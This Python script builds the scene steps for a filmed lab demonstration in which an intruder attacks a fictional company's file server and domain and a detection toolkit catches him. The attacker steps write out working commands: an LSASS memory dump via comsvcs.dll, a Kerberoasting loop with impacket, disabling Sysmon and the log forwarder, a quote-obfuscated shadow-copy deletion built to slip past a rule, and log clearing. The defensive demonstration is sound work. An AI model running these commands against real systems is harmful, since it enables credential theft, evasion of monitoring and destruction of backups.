"""The film of one intrusion at Corvane Financial, scene by scene.

A stolen account, eight public tests of Atomic Red Team and two steps by hand (the memory dump typed as the public
test writes it, the tickets asked for from the attacker's own machine), against a file server and its domain, and
RASD on the other side. What RASD expects of every test is written down and sealed before the
first of them runs (predictions.yml), and opened after the last. Nothing of RASD's own attack kit is used.

The strip under the desktop says what each side is after: red for the intruder, blue for the defender. Each has a desk of
his own: the intruder's console and his Remote Desktop window stand on one, the defender's terminal, browser and server
screen ("SOC console") on the other, and neither is ever seen behind the other.
"""

import json
import pathlib
import sys

HERE = pathlib.Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parents[1]))
from brand import text_px  # noqa: E402

ANALYST, KALI, CHROME, RDP, SOC = "analyst@soc - RASD", "kali - attacker console", "Google Chrome", "FreeRDP", "SOC console"
SEARCH = "127.0.0.1:8001/en-US/app/search/search"
BOTH_LOGS = "--profile windows-security-4688"          # process starts from Sysmon, and from the Security log's own copy (4688)
INBOX = "/var/lib/rasd-demo/inbox"
RULE_PAGE = "github.com/engziyad/RASD/blob/assurance-model/detect/detections/T1490_shadow_copy_deletion/rule.yml"
SHADOW_SPL = "/opt/rasd/queries/shadows/spl/T1490_shadow_copy_deletion.quote_inside_recovery_words.spl"
CLOSE_RDP = "for i in 1 2 3 4; do wmctrl -c FreeRDP || break; sleep 1; done"
CLOSE_SOC = "for i in 1 2 3; do wmctrl -c 'SOC console' || break; sleep 1; done"
SIGN_IN = "(xfreerdp /v:192.168.56.132 /u:itadmin /p:\"$(cat ~/.loot/fs01)\" /cert:ignore /size:1600x840 >/dev/null 2>&1 &)"
ONE_SHELL = "Get-Process powershell | ? Id -ne $PID | Stop-Process -Force; Set-Location C:\\; cls"
QUOTED = "cmd /c 'vssadmin del\"\"ete sha\"dows\" /for=C: /oldest /quiet'"


def cue(label, text, side="def", status=None):
    room = 1200 if status else 1536                    # brand.band: the text starts at 336, the status chip's room at 1536
    if text_px(text, 33) > room:
        raise ValueError(f"caption {text_px(text, 33) - room:.0f} px too long: {text}")
    return [{"do": "cue", "label": label, "text": text, "side": side, **({"status": status} if status else {})}]


def red(label, text, status=None):
    return cue(label, text, "atk", status)


def wait(s, **more):
    return [{"do": "wait", "s": s, **more}]


def desk(side):
    """Whose desk the scene is at from here on (off camera)."""
    return [{"do": "side", "side": side, "cut": True}]


def hidden(steps):
    return [{**s, "cut": True} for s in steps]


def clear(win):
    return [{"do": "focus", "win": win, "where": "body"}, {"do": "key", "keys": "ctrl+l"}]


def shell_cmd(session, win):
    def run(cmd, hold=7, timeout=900, must=None, speed=1.0):
        return [{"do": "run", "session": session, "cmd": cmd, "win": win, "hold": hold, "timeout": timeout, "speed": speed,
                 **({"must": must} if must else {})}]
    return run


analyst = shell_cmd("analyst", ANALYST)
kali = shell_cmd("kali", KALI)


def expect(spl, timeout=90, least=1):
    return [{"do": "expect", "spl": spl, "timeout": timeout, "least": least}]


def sysmon(words, timeout=90, least=1):
    return expect(f"index=sysmon host=FS01 EventCode=1 {words} _time>={{t0}}", timeout, least)


def rdp(lines, hold=3.5, settle=0.8, win=RDP):
    out = [{"do": "focus", "win": win, "where": "title"}, {"do": "wait", "s": settle}]
    for ln in lines:
        out += [{"do": "type", "text": ln}, {"do": "key", "keys": "Return"}, {"do": "wait", "s": hold}]
    return out


def soc(lines, hold=3.5):
    """The defender, on the server's screen."""
    return rdp(lines, hold=hold, win=SOC)


def open_soc_console(sensor=True):
    """The defender opens the server's screen from his own machine; the shell on it is proven off camera."""
    return (analyst("server-console 192.168.56.132", hold=1) +
            [{"do": "sh", "cmd": "true", "wait_win": SOC, "timeout": 90}, {"do": "wait", "s": 14}] +
            [{"do": "rdp_shell", "win": SOC, "sensor": sensor}])


def connect_rdp():
    """Open a fresh Remote Desktop to the file server as the stolen account (off camera)."""
    return hidden([{"do": "sh", "cmd": CLOSE_RDP}, {"do": "wait", "s": 6},
                   {"do": "focus", "win": KALI, "where": "body"}, {"do": "key", "keys": "ctrl+l"},
                   {"do": "type", "text": SIGN_IN},
                   {"do": "key", "keys": "Return"}, {"do": "wait", "s": 55}]) + [{"do": "rdp_shell"}]


def atomic(test, hold=8, args=""):
    technique, number = test.split("-")
    return rdp([f"Invoke-AtomicTest {technique} -TestNumbers {number}{args}"], hold=hold)


def view(query, chart="column", colours=None):
    """A search opened from its address, as a bookmark would open it."""
    q = json.dumps(query if query.startswith("|") else "search " + query)      # a generating command comes first, or finds nothing
    return [{"do": "focus", "win": CHROME, "where": "body"},
            {"do": "js", "expr": "location.href='http://" + SEARCH + "?earliest=-70m&latest=now&display.page.search.mode=fast"
                                 "&display.general.type=visualizations&display.page.search.tab=visualizations"
                                 f"&display.visualizations.type=charting&display.visualizations.charting.chart={chart}"
                                 + (f"&display.visualizations.charting.fieldColors={colours}" if colours else "") + "&q='"
                                 f"+encodeURIComponent({q}); 1"}]


def hunt(spl, hold=8):
    return [{"do": "focus", "win": CHROME, "where": "body"}, {"do": "url", "url": SEARCH}, {"do": "wait", "s": 5},
            {"do": "click", "sel": ".ace_editor"},
            {"do": "js", "expr": "(function(){const t=document.querySelector('.ace_text-input'); if(t){t.focus(); return 'focused'} return 'none'})()"},
            {"do": "wait", "s": 0.4}, {"do": "key", "keys": "ctrl+a BackSpace"},
            {"do": "type", "text": spl, "speed": 1.4}, {"do": "key", "keys": "Return"}, {"do": "wait", "s": hold}]


def hunt_wait(text, hold=8, timeout=900):
    return [{"do": "wait_page", "text": text, "rerun": "[aria-label=\"Search Button\"]", "every": 20, "timeout": timeout,
             "require": True}, {"do": "wait", "s": hold}]


def page(url, scrolls=4, each=4, first=6):
    out = [{"do": "focus", "win": CHROME, "where": "body"}, {"do": "url", "url": url}, {"do": "wait", "s": first}]
    for _ in range(scrolls):
        out += [{"do": "scroll", "n": 4}, {"do": "wait", "s": each}]
    return out


def write(name, steps):
    (HERE / f"{name}.json").write_text(json.dumps({"name": name, "steps": steps}, indent=1) + "\n", encoding="utf-8")


CONSOLE = ("$k='HKCU:\\Console'; foreach($p in $k,\"$k\\%SystemRoot%_System32_WindowsPowerShell_v1.0_powershell.exe\"){ if(Test-Path $p){ "
           "sp $p FaceName 'Consolas'; sp $p FontFamily 54; sp $p FontSize 0x160000; sp $p WindowPosition 0x40058 } }")
# the film has no yellow: PowerShell's own colours for a command and for a warning are, so this account gets others
COLOURS = ("$d=Split-Path $PROFILE; New-Item $d -ItemType Directory -Force | Out-Null; Set-Content $PROFILE '"
           "Set-PSReadLineOption -Colors @{Command=\"White\";Parameter=\"Gray\";Operator=\"Gray\";Number=\"White\";String=\"Cyan\";Variable=\"Cyan\"}; "
           "$h=$Host.PrivateData; $h.WarningForegroundColor=\"Cyan\"; $h.VerboseForegroundColor=\"Cyan\"; $h.DebugForegroundColor=\"Cyan\"'; exit")


def zoomed(url, first=6):
    """A page brought to 125%, once: the browser keeps the zoom of each site."""
    return [{"do": "focus", "win": CHROME, "where": "body"}, {"do": "url", "url": url}, {"do": "wait", "s": first},
            {"do": "key", "keys": "ctrl+0 ctrl+equal ctrl+equal"}, {"do": "wait", "s": 1}]


def s00_prep():
    old = "predictions.seal sealed.at run.yml run.results.json verdict.json alerts.csv health.txt silence.txt scan.txt healthy.jsonl now.jsonl intrusion.jsonl"
    return [
        {"do": "sh", "cmd": CLOSE_RDP + "; " + CLOSE_SOC}, {"do": "wait", "s": 4},
        *desk("def"),
        *zoomed(SEARCH, first=8),
        {"do": "click", "text": "Skip", "timeout": 5, "optional": True},
        {"do": "click", "sel": "[aria-label=\"Close AI assistant popover\"]", "timeout": 5, "optional": True},
        {"do": "one_tab"},
        *zoomed(RULE_PAGE), *zoomed("file:///home/analyst/case/assets.csv", first=3), {"do": "url", "url": SEARCH}, {"do": "wait", "s": 4},
        {"do": "prep", "cmd": "cp /opt/rasd/tools/lab/demo/films/corvane/predictions.yml /opt/rasd/tools/lab/demo/films/corvane/assets.csv ~/case/; rm -rf ~/case/extra; cd ~/case && rm -f " + old
                              + "; rm -f " + INBOX + "/atomic* " + INBOX + "/rasd-shell-*; ssh -o BatchMode=yes kali@192.168.56.128 \"rm -rf ~/op; mkdir -p ~/op\" 2>/dev/null"},
        # the server is made ready from the defender's side, so the first connection the network sees from the intruder's
        # machine is the intruder's own; its PowerShell is closed and opened again to take the larger type
        *clear(ANALYST), *open_soc_console(), *soc(["cls", CONSOLE, COLOURS], hold=5), {"do": "rdp_shell", "win": SOC, "fresh": True},
        *soc([ONE_SHELL, "Remove-Item C:\\*.akira, C:\\Temp\\p.cab, $env:USERPROFILE\\Desktop\\akira_readme.txt, $env:TEMP\\Invoke-AtomicTest-ExecutionLog.csv -EA 0",
              "wevtutil sl Microsoft-Windows-Sysmon/Operational /e:true; Start-Service SplunkForwarder; schtasks /Delete /TN spawn /F *> $null; vssadmin create shadow /for=C:; cls"], hold=10),
        {"do": "sh", "cmd": CLOSE_SOC}, {"do": "wait", "s": 4},
        *clear(ANALYST),
        # the intruder's console starts in his own folder
        *desk("atk"), *clear(KALI), *kali("mkdir -p ~/op && cd ~/op; clear", hold=1),
    ]


def s01_seal():
    b = desk("def")
    b += cue("Before the attack", "The rules as published. From here on, nobody touches them.")
    b += page(RULE_PAGE, scrolls=1, each=4, first=9)
    b += cue("Deceive", "The traps planted in the domain: is each one real, watched and tested?")
    b += clear(ANALYST) + analyst("rasd deceive", hold=10, must="agree")
    b += cue("Certify", "The rule that guards the backups. Can its words be written so it does not see them?")
    b += clear(ANALYST) + analyst("rasd certify --filter T1490_shadow_copy_deletion", hold=14, must="slips past")
    b += cue("Certify", "Three spellings walk past it. Known, written down, left open for now.", status="BLIND")
    b += wait(5)
    b += cue("Blindpath", "Every road to the domain controller, and where it can be walked with no alert")
    b += clear(ANALYST) + analyst("export-window --since=-30m --out healthy.jsonl", hold=3, must="records written")
    b += analyst("rasd blindpath healthy.jsonl --assets assets.csv --html blindpath.html | tail -16", hold=8)
    b += page("file:///home/analyst/case/blindpath.html", scrolls=3)
    b += cue("The prediction", "Ten attack steps, eight of them public tests. For each: which rule will fire, or none.")
    b += clear(ANALYST) + analyst("cat predictions.yml", hold=16)
    b += cue("The seal", "The prediction gets its fingerprint. It is opened after the last blow, not before.")
    b += analyst("sha256sum predictions.yml | tee predictions.seal; date -u +%FT%TZ | tee sealed.at", hold=8, must="[0-9a-f]{64}")
    return b


def s02_entry():
    b = desk("atk")
    b += red("The way in", "Two stolen passwords: one server's administrator, one employee. First, which door is open?")
    b += clear(KALI) + kali("nmap -Pn -n --open -p 88,135,389,445,3389 192.168.56.129 192.168.56.132", hold=7, must="3389/tcp")
    b += red("The way in", "No exploit, no malware. He signs in to the file server as its own administrator.")
    b += clear(KALI) + [{"do": "type", "text": SIGN_IN}, {"do": "key", "keys": "Return"}, {"do": "wait", "s": 55}]
    b += [{"do": "rdp_shell"}]
    b += red("Where am I?", "Administrator of this server. He asks the domain who works here.")
    b += rdp(["cls", "whoami"], hold=2.5) + atomic("T1087.002-1", hold=11)
    b += sysmon("\"net user /domain\"", 120)
    b += red("Access is denied", "King of one machine, a stranger to the domain. Then who runs it?", status="BLOCKED")
    b += rdp(["cls"], hold=1) + atomic("T1018-21", hold=11)
    b += sysmon("\"net group /domain\" \"Domain controllers\"", 120)
    b += wait(5)
    return b


def by_hand(test):
    """Note the UTC start of a step typed outside Atomic Red Team, before it is typed (off camera)."""
    return hidden([{"do": "prep", "cmd": f"mkdir -p ~/case/extra; date -u +%FT%TZ > ~/case/extra/{test}.at"}])


def s03_memory():
    b = desk("atk") + red("The fast way", "He wants more than an employee's password. Windows keeps secrets in one process: LSASS.")
    b += rdp(["cls", "$p=(Get-Process lsass).Id"], hold=2) + by_hand("T1003.001-2")
    b += rdp(["rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump $p C:\\Windows\\Temp\\lsass.dmp full"], hold=9)
    b += sysmon("comsvcs MiniDump", 120)
    b += expect("index=defender host=FS01 \"lsass.dmp\" \"<EventID>1117\" _time>={t0}", 240)
    b += hidden(wait(24))                              # the dump itself is quarantined some seconds after the command is named
    b += red("The guard was awake", "The antivirus knew it: half a minute later the dump was gone, still unread.", status="BLOCKED")
    b += rdp(["cls", "Test-Path C:\\Windows\\Temp\\lsass.dmp",
              "Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Windows Defender/Operational';Id=1117;StartTime=(Get-Date).AddMinutes(-5)} | "
              "% { $x=[xml]$_.ToXml(); $d=$x.Event.EventData.Data; '{0:HH:mm:ss}  {1}  {2}' -f $_.TimeCreated, "
              "($d | ? Name -eq 'Threat Name').'#text', ($d | ? Name -eq 'Action Name').'#text' }"], hold=8)
    b += red("The guard was awake", "A careful man does not push a guarded door twice.")
    b += wait(5)
    return b


SPNS = ["MSSQLSvc/sqlrpt01.lab.local:1433", "MSSQLSvc/sql01.lab.local:1433",
        "MSSQLSvc/sql02.lab.local:1433", "HTTP/intranet.lab.local", "HTTP/app01.lab.local:8443"]


def s04_bait():
    b = desk("atk")
    b += red("The quiet way", "The second password is an employee's. The domain answers him, even from this machine.") + clear(KALI)
    b += kali("impacket-getTGT \"lab.local/n.salem:$(cat ~/.loot/lab)\" -dc-ip 192.168.56.129 2>&1 | tail -2", hold=6, must="Saving ticket")
    b += red("A ticket for every service", "One roastable ticket per service account, each crackable offline at home.")
    b += by_hand("T1558.003-5")
    b += kali("export KRB5CCNAME=~/op/n.salem.ccache; for s in " + " ".join(SPNS) +
              "; do impacket-getST -k -no-pass -spn $s lab.local/n.salem -dc-ip 192.168.56.129 "
              ">/dev/null 2>&1 && echo \"  ticket  $s\"; done", hold=9, must="ticket  MSSQLSvc")
    b += expect("index=wineventlog host=LAB-DC01 \"4769\" svc_sqlreport _time>={t0}", 120)
    b += cue("One of them is not real", "sqlrpt01 was planted by RASD Deceive. No real job ever asks for its ticket.", status="ALERT")
    b += wait(9)
    return b


def s05_hold():
    b = red("If they throw him out", "A scheduled task and a run key: two ways back, both looking like nothing.")
    b = desk("atk") + hidden(rdp(["schtasks /Delete /TN spawn /F *> $null; cls"], hold=3)) + b
    b += rdp(["cls"], hold=1) + atomic("T1053.005-2", hold=8) + atomic("T1547.001-1", hold=8)
    b += sysmon("\"/Create /SC ONCE\"")
    b += red("What he came for", "The payroll of the company, packed with a tool Windows ships with.")
    b += rdp(["cls", "dir C:\\Shares\\Finance"], hold=5)
    b += atomic("T1560.001-11", hold=9, args=" -InputArgs @{input_file='C:\\Shares\\Finance\\payroll-summary-Oct.csv'; output_file='C:\\Temp\\p.cab'}")
    b += sysmon("makecab")
    return b


def s06_dark():
    b = desk("atk") + connect_rdp()
    b += red("Someone is watching", "Before the blow, he blinds the room. First the sensor's own log.")
    b += rdp(["cls", "wevtutil sl Microsoft-Windows-Sysmon/Operational /e:false",
              "wevtutil gl Microsoft-Windows-Sysmon/Operational | Select-Object -First 3"], hold=5)
    b += red("Someone is watching", "Then the courier that carries every log to the SIEM.")
    b += rdp(["Stop-Service SplunkForwarder -Force; Get-Service SplunkForwarder"], hold=9)
    b += red("Now he waits", "Not one log leaves this server any more. If anyone saw it, someone will move now.")
    b += wait(960)
    b += expect("index=rasd_alerts sourcetype=rasd:health FS01 silent _time>={t0}", 600)      # the watchdog has spoken before he strikes
    return b


def s07_blow():
    b = desk("atk") + red("No way back", "First the way home: the copies the company would recover from.")
    b += rdp(["cls", "vssadmin list shadows | Select-String 'Copy ID'"], hold=4) + atomic("T1490-1", hold=9)
    b += rdp(["vssadmin list shadows | Select-Object -Last 1"], hold=5)
    b += red("The blow", "One hundred files with the .akira ending, and a letter on the desktop.")
    b += rdp(["cls"], hold=1) + atomic("T1486-10", hold=16)
    b += rdp(["(dir C:\\*.akira).Count", "dir C:\\*.akira | Select-Object -First 6 Name, Length"], hold=5)
    b += red("The letter", "What the first person to sign in would find")
    b += rdp(["cls", "dir $env:USERPROFILE\\Desktop\\*.txt | Select-Object Name, Length, CreationTime | Format-List"], hold=8)
    b += red("Wiping his steps", "Last, he empties the System log, and he is gone. One log he never thought of.")
    b += rdp(["cls"], hold=1) + atomic("T1685.005-1", hold=9)
    b += rdp(["cls"], hold=2) + [{"do": "sh", "cmd": CLOSE_RDP}, {"do": "wait", "s": 5}]
    return b


def s08_silence():
    b = desk("def") + cue("The control room", "He blinded the server. He did not know that RASD listens for silence itself.")
    b += hunt('index=rasd_alerts sourcetype=rasd:health earliest=-30m | rex "host=\\"(?<server>[^\\"]+)" | table _time rasd_health subject server | sort _time', hold=3)
    b += hunt_wait("FS01", hold=9)
    b += cue("The control room", "The watchdog raised it by itself, before the blow: this server went silent.", status="ALERT")
    b += wait(6)
    b += view("| tstats count where index=sysmon OR index=wineventlog by _time host span=1m | timechart span=1m sum(count) by host | fillnull value=0",
              chart="line", colours='{"FS01":0x4C9AFF,"LAB-DC01":0x6B7688}')
    b += wait(14)
    b += cue("A flat line", "The domain controller still talks. The file server stopped in the middle of a sentence.")
    b += wait(9)
    b += cue("Health", "The watchdog is Health, running in the SIEM. What did this server take with it?")
    b += clear(ANALYST) + analyst("export-window --since=-10m --out now.jsonl", hold=3, must="records written")
    b += analyst("rasd health now.jsonl --baseline healthy.jsonl > health.txt; grep -E '^  silent|healthy ·' health.txt", hold=8, must="sends nothing at all")
    b += cue("Health", "It names the server, feed by feed. Every rule that read it now sees less.")
    b += wait(9)
    b += cue("Lights on", "He opens the server himself, and turns the sensor and the courier back on.")
    b += clear(ANALYST) + open_soc_console(sensor=False)
    b += soc(["cls", "wevtutil sl Microsoft-Windows-Sysmon/Operational /e:true; Start-Service SplunkForwarder", "Get-Service SplunkForwarder; cmd /c echo recording again"], hold=7)
    b += sysmon("\"recording again\"", 240)
    b += expect("index=wineventlog host=FS01 EventCode=4688 \"delete shadows /all /quiet\" earliest=-40m", 240)
    b += cue("The second log", "The sensor was off. Windows keeps a log of its own, and the courier now brings it in.")
    b += hunt('index=wineventlog host=FS01 EventCode=4688 earliest=-40m ("delete shadows" OR "cl System") | table _time NewProcessName CommandLine | sort _time', hold=3)
    b += hunt_wait("vssadmin.exe", hold=10)
    b += cue("The second log", "The backups deleted, the log emptied: every command, with its minute.", status="SEEN")
    b += wait(9)
    b += hidden(wait(330))                             # the SIEM's own searches read a slice five minutes after it closes
    b += cue("Silence", "Health watched the feeds; Silence watches each detection: which quiet is proof, which blind?")
    b += clear(ANALYST) + analyst("export-window --since=-100m --out intrusion.jsonl", hold=3, must="records written")
    b += analyst(f"rasd silence intrusion.jsonl {BOTH_LOGS} --html silence.html > silence.txt; sed -n '/Breaks in the record/,/breaks* in the record/p' silence.txt",
                 hold=13, must="of the watched time attested")
    b += page("file:///home/analyst/case/silence.html", scrolls=3)
    b += cue("Silence", "The gap has a first minute and a last. Inside it, no quiet is proof.", status="BLIND")
    b += wait(6)
    return b


def s09_thread():
    b = desk("def") + cue("Pull the thread", "What did the SIEM raise, from the first step until now?")
    b += hunt("index=rasd_alerts detection=* earliest=-90m | table _time detection | sort _time", hold=3)
    b += hunt_wait("honey_spn", hold=8)
    b += cue("The bait was taken", "One alert nobody can explain away: a ticket for a service nobody runs.", status="ALERT")
    b += wait(6)
    b += cue("The wire", "He could stop the server from talking. He could not stop the network from seeing him.")
    b += hunt("index=ndr sourcetype=zeek:json earliest=-90m | rex \"id.orig_h\\\":\\\"(?<from>[^\\\"]+).*?id.resp_h\\\":\\\"(?<to>[^\\\"]+)\\\",\\\"id.resp_p\\\":(?<port>\\d+)\" "
              "| search from=192.168.56.128 to IN (192.168.56.129, 192.168.56.132) | stats count min(_time) as first by from to port | convert ctime(first) | sort first", hold=3)
    b += hunt_wait("3389", hold=9)
    b += cue("Infer", "From each alert, backwards: what must have come before it, and was it seen?")
    b += clear(ANALYST) + analyst(f"rasd infer intrusion.jsonl {BOTH_LOGS} --assets assets.csv | sed '/^An alert for one step/,$d'", hold=16)
    return b


def s10_open():
    b = desk("def") + cue("Open the seal", "Same file, same fingerprint. Not one letter changed since before the attack.")
    b += clear(ANALYST) + analyst("cat sealed.at; sha256sum -c predictions.seal", hold=8, must="predictions.yml: OK")
    b += cue("What really ran", "Atomic Red Team keeps its own log of its tests. The two steps by hand are marked as such.")
    b += soc(["cls", "Compress-Archive $env:TEMP\\Invoke-AtomicTest-ExecutionLog.csv C:\\Temp\\atomic.zip -Force"], hold=4)
    b += soc(["curl.exe -s -T C:\\Temp\\atomic.zip http://192.168.57.5:8765/atomic.zip"], hold=4)
    b += clear(ANALYST) + analyst(f"atomic-run --log {INBOX}/atomic.zip --predictions predictions.yml --since $(cat sealed.at) --extra extra --out run.yml", hold=9, must="10 steps ran")
    b += analyst("siem-alerts --results run.results.json --out alerts.csv", hold=8)
    b += cue("Evidence", "Each step against both logs: what was expected, what fired, what the SIEM raised")
    b += clear(ANALYST) + analyst(f"rasd evidence --steps run.yml --logs intrusion.jsonl {BOTH_LOGS} --siem-alerts alerts.csv --json verdict.json", hold=24, must="as expected")
    return b


def s11_again():
    b = hidden([{"do": "sh", "cmd": CLOSE_SOC}, {"do": "wait", "s": 4}]) + desk("atk") + connect_rdp()
    b += hidden(rdp(["1..100 | % { Remove-Item C:\\test.$_.akira -EA 0 }; vssadmin create shadow /for=C:", "cls"], hold=10))
    b += red("He comes back", "He has read the same rules we have. This time he breaks the words themselves.")
    b += rdp([QUOTED], hold=7)
    b += sysmon("vssadmin \"/oldest /quiet\"")
    b += desk("def") + cue("The command ran", "Windows understood it. The sensor recorded it. The rule was looking for whole words.")
    b += hunt("index=sysmon host=FS01 EventCode=1 Image=*vssadmin.exe earliest=-4m | table _time CommandLine | sort - _time", hold=3)
    b += hunt_wait("/oldest /quiet", hold=8)
    b += cue("Shadow", "The gap Certify named at the start. A second rule for that gap, and only that gap.")
    b += clear(ANALYST) + analyst("rasd shadow --filter T1490_shadow_copy_deletion -v | tail -8", hold=13, must="3 closed, 0 open")
    b += clear(ANALYST) + analyst(f"fold -w 170 {SHADOW_SPL} | head -14; echo", hold=8)
    b += cue("Shadow", "It goes into the SIEM as a live alert: created")
    b += clear(ANALYST) + analyst("curl -sk -u admin:$SPLUNK_PASSWORD $SPLUNK_URL/servicesNS/admin/search/saved/searches -d name='RASD Shadow - T1490 quoted recovery words' --data-urlencode search@" + SHADOW_SPL + " -d is_scheduled=1 -d cron_schedule='*/5 * * * *' -d dispatch.earliest_time=-6m -d dispatch.latest_time=now -d alert_type='number of events' -d alert_comparator='greater than' -d alert_threshold=0 -d alert.track=1 -o /dev/null -w '%{http_code}\\n'", hold=6, must="^201\\s*$|\\n201", speed=1.6)
    b += desk("atk") + hidden([{"do": "rdp_shell"}] + rdp(["vssadmin create shadow /for=C:", "cls"], hold=10))
    b += red("The same trick", "It worked the first time. The same hand types the same words.")
    b += rdp([QUOTED], hold=7)
    b += sysmon("vssadmin \"/oldest /quiet\"", least=2)
    b += desk("def") + cue("This time", "The same trick, the same server. He asks the SIEM what fired.")
    b += hunt("| rest /servicesNS/-/-/alerts/fired_alerts/- splunk_server=local | search savedsearch_name=\"RASD Shadow*\" | where trigger_time>relative_time(now(),\"-9m\") | eval fired=strftime(trigger_time,\"%H:%M:%S\") | table savedsearch_name fired", hold=3)
    b += hunt_wait("RASD Shadow - T1490", hold=5)
    b += cue("This time", "RASD was waiting for him", status="ALERT")
    b += wait(8)
    b += expect("| rest /servicesNS/-/-/alerts/fired_alerts/- splunk_server=local | search savedsearch_name=\"RASD Shadow*\" | where trigger_time>={t0}", 60)
    return b


def s12_decide():
    b = desk("def") + cue("The decision", "All the techniques at once, on this intrusion's logs. What they tell each other:")
    b += clear(ANALYST) + analyst(f"rasd scan intrusion.jsonl {BOTH_LOGS} --assets assets.csv --baseline healthy.jsonl > scan.txt; "
                                  "grep -E '^(shadow|health|evidence|silence|blindpath|deceive|infer) |^  from ' scan.txt", hold=17, timeout=1500, must="from silence")
    b += cue("The decision", "One decision for every detection: deploy, prove first, fix first, or hold")
    b += clear(ANALYST) + analyst("sed -n '/^decisions/,/^  HOLD/p' scan.txt | cut -c1-172", hold=15, must="DEPLOY SILENT")
    b += cue("The decision", "What is still open, in order: the next thing to build")
    b += clear(ANALYST) + analyst("rasd gap-analysis | sed -n 1,26p", hold=13)
    return b


CARDS = {
    "s01-seal": ("1", "The seal", "def", "Before any attack he writes down what will be caught and what will be missed, and seals it."),
    "s02-entry": ("2", "The key", "atk", "He does not break in. A stolen administrator password opens the door."),
    "s03-memory": ("3", "The guarded door", "atk", "The fast way to the password of everyone who signed in here, if nobody is standing there."),
    "s04-bait": ("4", "The bait", "atk", "He leaves the machine alone and asks the domain politely. It gives him everything he asks for."),
    "s05-hold": ("5", "The foothold", "atk", "A way back in, and a bag for what he takes."),
    "s06-dark": ("6", "Lights out", "atk", "The most dangerous minute of an intrusion makes no sound at all."),
    "s07-blow": ("7", "The blow", "atk", "He is sure that nobody is watching now."),
    "s08-silence": ("8", "Silence is not proof", "def", "A quiet screen can mean that all is well, or a hand over the camera."),
    "s09-thread": ("9", "The thread", "def", "Every step leaves something behind. He walks it back to the door."),
    "s10-open": ("10", "The seal is opened", "def", "What was written before the attack, beside what happened."),
    "s11-again": ("11", "The second round", "both", "The defender leaves the stolen door open on purpose. The intruder comes back with a better trick."),
    "s12-decide": ("12", "The decision", "def", "Not \"are we protected\". What is proven, and what is still open."),
}


def main():
    scenes = {"s00-prep": s00_prep(), "s01-seal": s01_seal(), "s02-entry": s02_entry(), "s03-memory": s03_memory(),
              "s04-bait": s04_bait(), "s05-hold": s05_hold(), "s06-dark": s06_dark(), "s07-blow": s07_blow(),
              "s08-silence": s08_silence(), "s09-thread": s09_thread(), "s10-open": s10_open(), "s11-again": s11_again(),
              "s12-decide": s12_decide()}
    for name, steps in scenes.items():
        write(name, steps)
    items = [{"clip": "/var/lib/rasd-demo/2026-12-19/rec/signature.mp4"}]
    for name, (no, title, side, summary) in CARDS.items():
        items += [{"card": "scene", "no": no, "title": title, "side": side, "summary": summary, "seconds": 6}, {"act": name}]
        if name == "s10-open":
            items.append({"ledger": "ledger.json", "seconds": 26})
    items += [{"board": "summary.json", "seconds": 30}, {"card": "closing", "seconds": 7}]
    (HERE / "film.json").write_text(json.dumps({"items": items}, indent=1) + "\n", encoding="utf-8")
    print(" ".join(scenes))


if __name__ == "__main__":
    main()
